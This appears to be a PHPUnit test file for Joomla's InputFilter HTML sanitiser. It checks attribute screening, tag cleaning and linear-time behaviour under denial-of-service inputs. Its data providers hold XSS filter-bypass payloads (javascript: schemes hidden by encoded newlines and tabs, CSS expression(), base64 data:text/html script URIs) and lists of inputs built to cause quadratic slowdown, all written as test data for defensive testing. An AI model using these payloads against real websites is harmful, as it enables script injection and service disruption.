			'relative path'             => array('/images/sample-document.pdf'),
			'parent path'               => array('../index.html'),
			'anchor'                    => array('#anchor'),
			'mailto'                    => array('mailto:sam@example.com'),
			'tel'                       => array('tel:+4912345678'),
			'base64 image data uri'     => array('data:image/png;base64,iVBORw0KGgo='),
			'multibyte text'            => array('Grüße &amp; Küsse'),
			'astral plane numeric ref'  => array('java&#x1F600;script-emoji.png'),
			'non-ASCII unterminated ref' => array('java&#200script-file.png'),
			'word javascript in text'   => array('read-more-about-javascript.html'),
		);
	}

	/**
	 * Harmless values must not be flagged by checkAttribute().
	 *
	 * @param   string  $value  The attribute value to check.
	 *
	 * @return  void
	 *
	 * @dataProvider harmlessAttributeValues
	 */
	public function testCheckAttributeAllowsHarmlessValues($value)
	{
		$this->assertFalse(
			InputFilter::checkAttribute(array('href', $value)),
			'checkAttribute() must not flag a harmless attribute value'
		);
	}

	/**
	 * The `expression` check must stay limited to the style attribute.
	 *
	 * @return  void
	 */
	public function testCheckAttributeOnlyFlagsExpressionOnStyleAttribute()
	{
		$this->assertTrue(
			InputFilter::checkAttribute(array('style', 'width:expression(alert(1))')),
			'A CSS expression in a style attribute must be flagged'
		);

		$this->assertFalse(
			InputFilter::checkAttribute(array('title', 'a mathematical expression')),
			'The word expression outside of a style attribute must not be flagged'
		);
	}

	/**
	 * Data provider for attribute values with encoded or literal whitespace, filtered with the default blacklist.
	 *
	 * @return  array
	 */
	public static function encodedWhitespaceAttributes()
	{
		return array(
			// cleanAttributes() removes the "&#" of numeric references, which leaves an inert value
			'numeric line feed'          => array(
				'<a href="java&#10;script:alert(1)">click</a>',
				'<a href="java10;script:alert(1)">click</a>',
			),
			'hex line feed'              => array(
				'<a href="java&#xA;script:alert(1)">click</a>',
				'<a href="javaxA;script:alert(1)">click</a>',
			),
			'NewLine entity'             => array('<a href="java&NewLine;script:alert(1)">click</a>', '<a>click</a>'),
			'NewLine entity in img'      => array('<img src="java&NewLine;script:alert();" />', '<img />'),
			'Tab entity'                 => array('<a href="java&Tab;script:alert(1)">click</a>', '<a>click</a>'),
			'newline in attribute value' => array("<span title=\"foo\nbar\"></span>", '<span title="foobar"></span>'),
			'tab in html data uri'       => array(
				"<a href=\"data:text/\thtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
				'<a>Data link</a>',
			),
			'carriage return in html data uri' => array(
				"<a href=\"data:text/\rhtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
				'<a>Data link</a>',
			),
		);
	}

	/**
	 * Encoded or literal whitespace inside an attribute value must not hide a dangerous scheme.
	 *
	 * @param   string  $data    The input
	 * @param   string  $expect  The expected result
	 *
	 * @return  void
	 *
	 * @dataProvider encodedWhitespaceAttributes
	 */
	public function testCleanStripsSchemesHiddenByWhitespace($data, $expect)
	{
		$filter = new InputFilter(null, null, 1, 1);

		$this->assertSame($expect, $filter->clean($data, 'html'));
	}

	/**
	 * Data provider for malformed and nested tags, pinning the output of the tag cleaning.
	 *
	 * @return  array  The input, the expected output with `a` and `b` allowed, and with the default blacklist
	 */
	public static function tagCleaningCases()
	{
		return array(
			'malformed tags'                  => array('a<b<c>', 'a', 'a<c />'),
			'malformed tags before a tag'     => array('a<b<a x="1">', 'a<a x="1" />', 'a<a x="1" />'),
			'nested tag open'                 => array('<a <b>', 'a <b />', 'a <b />'),
			'double open'                     => array('x<<y>', 'x', 'x<y />'),
			'double open and close'           => array('<<a>>', '<a />>', '<a />>'),
			'nested open with content'        => array('<a<b>c</a>', 'a<b />c</a>', 'a<b />c</a>'),
			'unterminated tag'                => array('<a x', 'a x', 'a x'),
			'unterminated tag with attribute' => array('<a x="1"', 'a x="1"', 'a x="1"'),
			'single tag'                      => array('<a x="1">', '<a x="1" />', '<a x="1" />'),
			'closed and single tag'           => array('<b>x</b><b>', '<b>x</b><b />', '<b>x</b><b />'),
			'closing tag of a longer name'    => array('<a>x</ab>', '<a />x', '<a>x</ab>'),
			'closing tag of a shorter name'   => array('<ab>x</a>', 'x</a>', '<ab />x</a>'),
			'tag name with a newline'         => array("<a\n>x</a\n>", 'x', "<a\n>x</a\n>"),
			'tag name with a newline, closed' => array("<a\n>x</a>", 'x</a>', "<a\n />x</a>"),
			'attributes of all kinds'         => array('<a x="1" y z/ w=2>', '<a x="1" />', '<a x="1" />'),
			'quoted greater than'             => array('<a x="a b" y="c>d">t</a>', '<a x="a b" y="">d">t</a>', '<a x="a b" y="">d">t</a>'),
			'attributes without values'       => array('<b a a a >', '<b />', '<b />'),
			'only opens'                      => array('<<<', '', ''),
			'slash after attribute'           => array('<a href="x"/>', '<a href="x" />', '<a href="x" />'),
			'slash with spaces'               => array('<a / >', '<a />', '<a />'),
		);
	}

	/**
	 * Execute a test case for the tag cleaning of malformed and nested tags.
	 *
	 * @param   string  $data           The input
	 * @param   string  $expectAllowed  The expected result with the tags a and b allowed
	 * @param   string  $expectBlocked  The expected result with the default blacklist
	 *
	 * @return  void
	 *
	 * @dataProvider tagCleaningCases
	 */
	public function testCleanTags($data, $expectAllowed, $expectBlocked)
	{
		$allowed = new InputFilter(array('a', 'b'), array('href', 'x', 'y', 'z', 'w'));
		$blocked = new InputFilter(array(), array(), 1, 1);

		$this->assertSame($expectAllowed, $allowed->clean($data, 'html'), 'With the tags a and b allowed');
		$this->assertSame($expectBlocked, $blocked->clean($data, 'html'), 'With the default blacklist');
	}

	/**
	 * Data provider for attribute values wrapped in single quotes, pinning the output.
	 *
	 * @return  array  The input and the expected output; the same with `a` allowed and with the default blacklist
	 */
	public static function quotedAttributeCases()
	{
		return array(
			'even number of quotes'       => array('<a x="' . str_repeat("'", 6) . '">', '<a x="" />'),
			'odd number of quotes'        => array('<a x="' . str_repeat("'", 7) . '">', '<a x="" />'),
			'quotes around a value'       => array("<a x=\"'''a'''\">", '<a x="a" />'),
			'more quotes in front'        => array("<a x=\"'''a'\">", "<a x=\"''a\" />"),
			'more quotes behind'          => array("<a x=\"'a'''\">", "<a x=\"a''\" />"),
			'quotes around spaces'        => array("<a x=\"'' a b ''\">", '<a x=" a b " />'),
			'quotes around zero'          => array("<a x=\"'''0'''\">", '<a x="0" />'),
			'quotes around a backslash'   => array("<a x=\"''a\\\\b''\">", '<a x="ab" />'),
			'quotes around &#'            => array("<a x=\"''a&#b''\">", '<a x="ab" />'),
			'quotes around &tab;'         => array("<a x=\"''&tab;a''\">", '<a x="a" />'),
			'quotes around a data URI'    => array("<a x=\"''data:text/html,x''\">", '<a />'),
			'quotes around a script URL'  => array("<a x=\"''javascript:alert(1)''\">", '<a />'),
			'quotes around an expression' => array("<a x=\"''a:expression(1)''\">", '<a x="a(1)" />'),
			'single quoted value'         => array("<a x='''a'''>", '<a x="a" />'),
			'quote after unquoted values' => array('<a x=y x=y x=y "">', '<a x="y x=y x=y " />'),
		);
	}

	/**
	 * Execute a test case for attribute values wrapped in single quotes.
	 *
	 * @param   string  $data    The input
	 * @param   string  $expect  The expected result
	 *
	 * @return  void
	 *
	 * @dataProvider quotedAttributeCases
	 */
	public function testCleanQuotedAttributes($data, $expect)
	{
		$allowed = new InputFilter(array('a'), array('x'));
		$blocked = new InputFilter(array(), array(), 1, 1);

		$this->assertSame($expect, $allowed->clean($data, 'html'), 'With the tag a allowed');
		$this->assertSame($expect, $blocked->clean($data, 'html'), 'With the default blacklist');
	}

	/**
	 * An attribute whose value fails a check only once its quotes are stripped is not removed early while
	 * escapeAttributeValues() would still change the attribute after it once that is the first of the tag.
	 *
	 * @return  void
	 */
	public function testCleanQuotedAttributeRemovedInTheSamePass()
	{
		$filter = new InputFilter(array(), array(), 1, 1);

		$this->assertSame(
			"<a x=\"''(1)\" />",
			$filter->clean("<a y=\"''''data:x''''\" x=\"'''':expression(1)''\">", 'html')
		);
		$this->assertSame(
			"<a x=\":expression(1)''\" />",
			$filter->clean("<a y=\"''''data:x''''\" x=\"'':expression(1)''''\">", 'html')
		);
	}

	/**
	 * The quotes of an attribute without a name, which the next pass reads back differently, are stripped pass by pass.
	 *
	 * @return  void
	 */
	public function testCleanQuotedAttributeWithoutName()
	{
		$filter = new InputFilter(array(), array(), 1, 1);

		$this->assertSame("<a x=\"\" y=\"''b'' /\" />", $filter->clean("<a x=\"\" =\\'/\" y=\"''b''\" />", 'html'));
	}

	/**
	 * Payloads which made cleanTags() and escapeAttributeValues() quadratic in the length of the input.
	 *
	 * The complexity test compares the runtime for an input with the runtime for an input four times
	 * as large. A linear implementation needs about four times as long, a quadratic one about sixteen
	 * times, so the limit in between detects a regression independent of the speed of the machine.
	 *
	 * @return  array  The snippet to repeat, the filter type and whether to use the default blacklist
	 */
	public static function dosPayloads()
	{
		return array(
			'unterminated tag opens (string)' => array('<a x', 'string', false),
			'unterminated tag opens (html)'   => array('<a x', 'html', false),
			'only tag opens'                  => array('<<<<', 'string', false),
			'malformed tags'                  => array('a<b<c>', 'html', false),
			'malformed tags without close'    => array('a<b<a x="1">', 'html', false),
			'nested tag opens'                => array('<a <b>', 'html', false),
			'plain tags'                      => array('<a>', 'html', false),
			'closing tags'                    => array('</a>', 'html', false),
			'attributes without values'       => array('<a x x x x>', 'html', false),
			'attributes with values'          => array('<a x="1" y z/ w=2>', 'html', false),
			'quoted attribute values'         => array('<a x="1">', 'html', false),
			'unterminated attribute values'   => array('<a x="1', 'html', false),
			'blocked tags'                    => array('<script x', 'string', false),
			'tags with the default blacklist' => array('<b x>', 'html', true),
			'malformed tags, blacklist'       => array('a<b<c>', 'html', true),
		);
	}

	/**
	 * Filtering must take linear time in the length of the input.
	 *
	 * @param   string   $snippet    The snippet which is repeated
	 * @param   string   $type       The filter type
	 * @param   boolean  $blacklist  Whether to use the default blacklist instead of allowing a and b
	 *
	 * @return  void
	 *
	 * @dataProvider dosPayloads
	 */
	public function testFilteringScalesLinearly($snippet, $type, $blacklist)
	{
		$small = str_repeat($snippet, 20000);
		$large = str_repeat($snippet, 80000);

		$this->assertScalesLinearly($small, $large, $type, $blacklist);
		$this->assertWorkScalesLinearly($small, $large, $type, $blacklist);
	}

	/**
	 * Filtering must take linear time for many different tag names, and for a single tag with many attributes.
	 *
	 * @return  void
	 */
	public function testFilteringScalesLinearlyForManyNamesAndAttributes()
	{
		$names = function ($count) {
			$source = '';

			for ($i = 0; $i < $count; $i++)
			{
				$source .= '<t' . $i . '>';
			}

			return $source;
		};

		// Each different tag name needs its own closing tag search
		$this->assertScalesLinearly($names(10000), $names(40000), 'html', true);

		// Malformed tags after many different tag names
		$this->assertScalesLinearly(
			$names(5000) . str_repeat('a<b<c>', 10000),
			$names(20000) . str_repeat('a<b<c>', 40000),
			'html',
			true
		);

		// A single tag with many attributes
		$this->assertScalesLinearly(
			'<b ' . str_repeat('a ', 20000) . '>',
			'<b ' . str_repeat('a ', 80000) . '>',
			'string',
			false
		);
	}

	/**
	 * Filtering must take linear time for an attribute value wrapped in many single quotes, which
	 * lost one pair of quotes per pass of remove().
	 *
	 * @return  void
	 */
	public function testFilteringScalesLinearlyForQuotedValues()
	{
		$quotes = function ($count, $value = '') {
			return '<a x="' . str_repeat("'", $count) . $value . str_repeat("'", $count) . '">';
		};

		$this->assertScalesLinearly($quotes(10000), $quotes(40000), 'html', false);
		$this->assertScalesLinearly($quotes(10000), $quotes(40000), 'html', true);
		$this->assertScalesLinearly($quotes(10000, 'a=b / c'), $quotes(40000, 'a=b / c'), 'html', true);
	}

	/**
	 * Input that still changes after 20 cleaning passes has all its tags removed.
	 *
	 * @return  void
	 */
	public function testCleanStopsAfterTwentyPasses()
	{
		$filter = new InputFilter(array('a', 'b'), array('x', 'y'));

		// Each pass removes one "&#", so these need 20 and 21 passes
		$this->assertSame('<a x="">t</a>', $filter->clean('<a x="' . str_repeat('&', 19) . str_repeat('#', 19) . '">t</a>', 'html'));
		$this->assertSame('t', $filter->clean('<a x="' . str_repeat('&', 20) . str_repeat('#', 20) . '">t</a>', 'html'));

		// Each pass removes one "&tab;"
		$this->assertSame(
			'a  b',
			$filter->clean('<b>a</b> <a x="' . str_repeat('&ta', 30) . str_repeat('b;', 30) . '"> < b', 'html')
		);
	}

	/**
	 * Filtering must take linear time for attribute values which lose one layer per cleaning pass.
	 *
	 * @return  void
	 */
	public function testFilteringScalesLinearlyForLayeredValues()
	{
		$numeric = function ($count) {
			return '<a x="' . str_repeat('&', $count) . str_repeat('#', $count) . '">';
		};

		$named = function ($count) {
			return '<a x="' . str_repeat('&ta', $count) . str_repeat('b;', $count) . '">';
		};

		$this->assertScalesLinearly($numeric(10000), $numeric(40000), 'html', true);
		$this->assertScalesLinearly($named(5000), $named(20000), 'html', true);
		$this->assertScalesLinearly($numeric(10000), $numeric(40000), 'string', false);
	}

	/**
	 * Tags with many attributes before a quote which is far away or never closed, which made the
	 * attribute loop search for the quote again for every attribute.
	 *
	 * @return  array  A function building the source for a size in bytes, and whether to use the default blacklist
	 */
	public static function attributesBeforeAQuote()
	{
		$shapes = array(
			'names, then two quotes'     => function ($n) { return '<a' . str_repeat(' x', $n / 2) . ' "">'; },
			'names, then one quote'      => function ($n) { return '<a' . str_repeat(' x', $n / 2) . ' ">'; },
			'unquoted values, one quote' => function ($n) { return '<a' . str_repeat(' x=y', $n / 4) . ' ">'; },
			'values without names'       => function ($n) { return '<a' . str_repeat(' =a', $n / 3) . '">'; },
			'equals and slashes'         => function ($n) { return '<a ' . str_repeat('x= / ', $n / 5) . '">'; },
			'quote in the middle'        => function ($n) { return '<a' . str_repeat(' x', $n / 4) . ' "' . str_repeat(' x', $n / 4) . '">'; },
		);

		$cases = array();

		foreach ($shapes as $name => $shape)
		{
			$cases[$name . ', blacklist'] = array($shape, true);
			$cases[$name . ', a allowed'] = array($shape, false);
		}

		return $cases;
	}

	/**
	 * Filtering must take linear time for a tag with many attributes before a quote.
	 *
	 * @param   callable  $shape      Builds the source for a size in bytes
	 * @param   boolean   $blacklist  Whether to use the default blacklist instead of allowing a and b
	 *
	 * @return  void
	 *
	 * @dataProvider attributesBeforeAQuote
	 */
	public function testFilteringScalesLinearlyForAttributesBeforeAQuote($shape, $blacklist)
	{
		// The searches are fast enough that the runtime only shows the quadratic growth for large inputs
		$this->assertWorkScalesLinearly($shape(25000), $shape(100000), 'html', $blacklist);
	}

	/**
	 * Many different opening tag names must need little memory: a filter which keeps no tag never looks
	 * for closing tags, and names which no closing tag starts like are not indexed.
	 *
	 * @return  void
	 */
	public function testOpeningTagNamesNeedLittleMemory()
	{
		if (!\function_exists('memory_reset_peak_usage'))
		{
			$this->markTestSkipped('memory_reset_peak_usage() needs PHP 8.2 or later');
		}

		$names = function ($size) {
			$source = '';

			for ($i = 0; \strlen($source) < $size; $i++)
			{
				$source .= '<t' . base_convert((string) $i, 10, 36) . '>';
			}

			return $source;
		};

		$cases = array(
			'string, no tags kept' => array(new InputFilter(), $names(6000000), 'string'),
			'html, a allowed'      => array(new InputFilter(array('a')), $names(6000000), 'html'),
			'html, blacklist'      => array(new InputFilter(array(), array(), 1, 1), $names(1000000), 'html'),
		);

		foreach ($cases as $name => $case)
		{
			list($filter, $source, $type) = $case;

			memory_reset_peak_usage();
			$before = memory_get_usage();
			$filter->clean($source, $type);

			$this->assertLessThan(4 * \strlen($source), memory_get_peak_usage() - $before, $name);
		}
	}

	/**
	 * The search for closing tags must need memory of about the size of the input, also for many closing tags.
	 *
	 * @return  void
	 */
	public function testClosingTagSearchNeedsLittleMemory()
	{
		if (!\function_exists('memory_reset_peak_usage'))
		{
			$this->markTestSkipped('memory_reset_peak_usage() needs PHP 8.2 or later');
		}

		$source = '<b>';

		for ($i = 0; \strlen($source) < 1000000; $i++)
		{
			$source .= '</' . base_convert((string) $i, 10, 36);
		}

		foreach (array(new InputFilter(array(), array(), 1, 1), new InputFilter(array('b'))) as $filter)
		{
			memory_reset_peak_usage();
			$before = memory_get_usage();
			$filter->clean($source, 'html');

			$this->assertLessThan(10 * \strlen($source), memory_get_peak_usage() - $before);
		}
	}

	/**
	 * A one megabyte payload of unterminated tag opens, as any request can send to a field filtered
	 * as a string, must be filtered in well under a second.
	 *
	 * @return  void
	 */
	public function testLargeMalformedPayloadIsFilteredQuickly()
	{
		$filter = new InputFilter();
		$start  = microtime(true);

		$filter->clean(str_repeat('<a x', 256 * 1024), 'string');

		$this->assertLessThan(2.0, microtime(true) - $start);
	}

	/**
	 * Assert that filtering the large source takes no more than about four times as long as the small one.
	 *
	 * @param   string   $small      The small source
	 * @param   string   $large      The source about four times as large
	 * @param   string   $type       The filter type
	 * @param   boolean  $blacklist  Whether to use the default blacklist instead of allowing a and b
	 *
	 * @return  void
	 */
	private function assertScalesLinearly($small, $large, $type, $blacklist)
	{
		$filter = $this->filterForScaling($blacklist);

		// The fastest of a few runs, so a busy machine does not fail the test
		$runtime = function ($source, $runs) use ($filter, $type) {
			$fastest = INF;

			for ($i = 0; $i < $runs; $i++)
			{
				$start = microtime(true);
				$filter->clean($source, $type);
				$fastest = min($fastest, microtime(true) - $start);
			}

			return $fastest;
		};

		// Guard against a division by (almost) zero on very fast machines
		$smallRuntime = max($runtime($small, 3), 0.02);
		$largeRuntime = $runtime($large, 2);

		$factor = $largeRuntime / $smallRuntime;

		$this->assertLessThan(
			8.0,
			$factor,
			sprintf(
				'Filtering %d KB took %.3fs and %d KB took %.3fs (factor %.1f): the filter is no longer linear in the length of its input.',
				\strlen($small) / 1024,
				$smallRuntime,
				\strlen($large) / 1024,
				$largeRuntime,
				$factor
			)
		);
	}

	/**
	 * Assert that filtering the large source scans no more than about four times the bytes of the small one.
	 *
	 * The bytes the string searches of InputFilter scan are counted in a copy of the class, so the check
	 * does not depend on the speed of the machine.
	 *
	 * @param   string   $small      The small source
	 * @param   string   $large      The source about four times as large
	 * @param   string   $type       The filter type
	 * @param   boolean  $blacklist  Whether to use the default blacklist instead of allowing a and b
	 *
	 * @return  void
	 */
	private function assertWorkScalesLinearly($small, $large, $type, $blacklist)
	{
		$class = self::countingFilterClass();

		$filter = $blacklist
			? new $class(array(), array(), 1, 1)
			: new $class(array('a', 'b'), array('href', 'x', 'y', 'z', 'w'));

		self::$scannedBytes = 0;
		$filter->clean($small, $type);
		$smallWork = max(self::$scannedBytes, \strlen($small));

		self::$scannedBytes = 0;
		$filter->clean($large, $type);
		$largeWork = self::$scannedBytes;

		$this->assertLessThan(
			8.0,
			$largeWork / $smallWork,
			sprintf(
				'Filtering %d KB scanned %d bytes and %d KB scanned %d bytes: the filter is no longer linear in the length of its input.',
				\strlen($small) / 1024,
				$smallWork,
				\strlen($large) / 1024,
				$largeWork
			)
		);
	}

	/**
	 * The bytes scanned by the string searches of the copy of InputFilter made by countingFilterClass().
	 *
	 * @var  integer
	 */
	public static $scannedBytes = 0;

	/**
	 * Make a copy of InputFilter in another namespace which counts the bytes its string searches scan.
	 *
	 * @return  string  The name of the class
	 */
	private static function countingFilterClass()
	{
		$class = __NAMESPACE__ . '\\Counting\\InputFilter';

		if (!class_exists($class, false))
		{
			$reflection = new \ReflectionClass(InputFilter::class);
			$code       = file_get_contents($reflection->getFileName());
			$code       = str_replace('namespace Joomla\Filter;', 'namespace ' . __NAMESPACE__ . '\\Counting;', $code, $namespaces);
			$code       = str_replace(
				'$position = strpos($haystack, $needle, $start);',
				'$position = strpos($haystack, $needle, $start); \\' . __CLASS__
				. '::$scannedBytes += ($position === false ? \strlen($haystack) : $position) - $start;',
				$code,
				$searches
			);

			if ($namespaces !== 1 || $searches !== 1)
			{
				throw new \RuntimeException('The string search of InputFilter could not be counted');
			}

			eval('?>' . $code);
		}

		return $class;
	}

	/**
	 * The filter for the scaling tests.
	 *
	 * @param   boolean  $blacklist  Whether to use the default blacklist instead of allowing a and b
	 *
	 * @return  InputFilter
	 */
	private function filterForScaling($blacklist)
	{
		return $blacklist
			? new InputFilter(array(), array(), 1, 1)
			: new InputFilter(array('a', 'b'), array('href', 'x', 'y', 'z', 'w'));
	}
}
